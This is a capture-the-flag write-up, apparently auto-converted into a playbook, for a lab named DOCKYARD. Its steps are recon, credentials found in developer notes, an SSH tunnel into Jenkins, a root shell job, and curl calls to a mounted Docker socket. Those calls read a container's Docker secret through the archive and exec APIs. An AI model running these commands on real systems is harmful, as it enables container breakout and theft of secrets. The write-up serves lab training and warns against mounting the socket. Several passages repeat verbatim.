# DOCKYARD — Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-10F49B41E9A1D967`
> Repository: amdjadmoh/ctf-writeups
> Original path: myChallenges/nmctf/dockyard/writeup.md
> Source: https://github.com/amdjadmoh/ctf-writeups/blob/5cbab259e53d87751b68d9e9a488643ad1ab17d4/myChallenges/nmctf/dockyard/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Unknown
**Difficulty:** 

## Description

This challenge is a realistic pentest scenario: move through the network, chain misconfigurations, and break out of a container through a mounted Docker socket.

## Concept

This challenge is a realistic pentest scenario: move through the network, chain misconfigurations, and break out of a container through a mounted Docker socket.

## Objective

Reproduce the documented solution for DOCKYARD — Writeup and recover the flag.

## Prerequisites

- We SSH into a jumpbox as ctf (password: <REDACTED_SECRET>

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- What's on this machine?
- Step 2: The Developer Left Notes (Thanks, 4mdj4d)
- What's on the network?
- Step 3: Port Forward and Get Into Jenkins

## Tools

nmap, curl, netcat, file, docker

## Phases

### analysis: What's on this machine?

Start with basic recon: who are we, what is here, and what can we reach? The ctf user is low privilege, but the box contains notes, configs, and other files worth checking. That is the attack surface.

```bash
# Who am I? What can I do?
whoami
id
uname -a

# What's in my home directory?
ls -la
```

### analysis: Step 2: The Developer Left Notes (Thanks, 4mdj4d)

Back to the home directory. We saw developer_notes.txt during enumeration. Reading it reveals: The notes give us four useful facts: A Jenkins instance is on the network. The creds are admin / 4mdj4d_dz_sec_2026. The docker binary was removed from the Jenkins runner, but the socket is still mounted. A vault container is present with a secret loaded via Docker secrets. At this point the path is clear: abuse Jenkins, find the Docker socket, and read the secret from the vault container.

Documented artifact:
Hey Karim,
Vault container is live. Secret's loaded via Docker secrets as discussed. Jenkins is great !
, I removed the docker binary from it  so interns can't mess with production containers again (remember last Thursday? lol)
Creds are still the temp ones: admin / 4mdj4d_dz_sec_2026
I'll rotate them after the audit. Don't remind me.

**Expected:** reveals: The notes give us four useful facts: A Jenkins instance is on the network.

### analysis: What's on the network?

The jumpbox has nmap, curl, and netcat, which is enough for internal recon. A Jenkins instance is on port 8080.

```bash
# What's my IP and network range?
ip addr show

# Quick port scan on the live hosts
nmap --T4 {target_ip}/24
```

### analysis: Step 3: Port Forward and Get Into Jenkins

Jenkins was identified at {target_ip}:8080 during enumeration. Set up an SSH tunnel to access it from the host browser: Then open http://localhost:8080 in the browser and log in with the credentials from the notes.

```bash
ssh -L 8080:jenkins:8080 ctf@localhost -p 9134
```

### analysis: Step 5: Create a Malicious Pipeline Job

Create a new Freestyle project on the Jenkins runner. Add an Execute shell build step. First, confirm access and inspect the environment: Run it and check the console output: The job runs as root. docker.sock exists. The docker command is not installed. So we have the socket but no CLI. That is the whole point of this challenge.

```bash
whoami
ls -la /var/run/
```

**Expected:** output: The job runs as root.

### analysis: Step 6: Raw Docker API Over curl

The Docker socket is just a Unix domain socket that speaks HTTP. You do not need the docker binary; curl is enough. List all containers to confirm the target: The response includes secure-vault. The container ID is also present, but the name works in most API calls.

```bash
curl -s --unix-socket /var/run/dind/docker.sock http://localhost/containers/json?all=true | jq .
```

### flag_recovery: Step 7: Grab the Flag

The Docker API has an endpoint to download files from a container's filesystem: It returns a tar archive, so we pipe it through tar to extract the content to stdout: And there it is: The flag says it all: never mount the docker socket.

Documented artifact:
GET /containers/{id}/archive?path=/path/to/file

**Expected:** returns a tar archive, so we pipe it through tar to extract the content to stdout: And there it is: The flag says it all: never mount the docker socket.

### flag_recovery: Step 7: Grab the Flag (command 2)

The Docker API has an endpoint to download files from a container's filesystem: It returns a tar archive, so we pipe it through tar to extract the content to stdout: And there it is: The flag says it all: never mount the docker socket.

```bash
curl -s --unix-socket /var/run/dind/docker.sock \
  "http://localhost/containers/e6d99222fa20a52aae9a71faa99013430e15a5d7ad032a57228fa7516be29aad/archive?path=/run/secrets/audit_token" | tar -xO
```

**Expected:** returns a tar archive, so we pipe it through tar to extract the content to stdout: And there it is: The flag says it all: never mount the docker socket.

### flag_recovery: Step 7: Grab the Flag (command 3)

The Docker API has an endpoint to download files from a container's filesystem: It returns a tar archive, so we pipe it through tar to extract the content to stdout: And there it is: The flag says it all: never mount the docker socket.

Documented artifact:
<REDACTED_FLAG>

**Expected:** returns a tar archive, so we pipe it through tar to extract the content to stdout: And there it is: The flag says it all: never mount the docker socket.

### analysis: Alternative: Exec API

The Exec API is another option:

```bash
# Create an exec instance
EXEC_ID=$(curl -s -X POST --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"AttachStdout": true, "Cmd": ["cat", "/run/secrets/audit_token"]}' \
  http://localhost/containers/secure-vault/exec | jq -r .Id)

# Start it
curl -s -X POST --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Detach": false, "Tty": false}' \
  http://localhost/exec/$EXEC_ID/start
```

## Source

- Repository: `amdjadmoh/ctf-writeups`
- Path: `myChallenges/nmctf/dockyard/writeup.md`
- Commit: `5cbab259e53d87751b68d9e9a488643ad1ab17d4`
- URL: https://github.com/amdjadmoh/ctf-writeups/blob/5cbab259e53d87751b68d9e9a488643ad1ab17d4/myChallenges/nmctf/dockyard/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
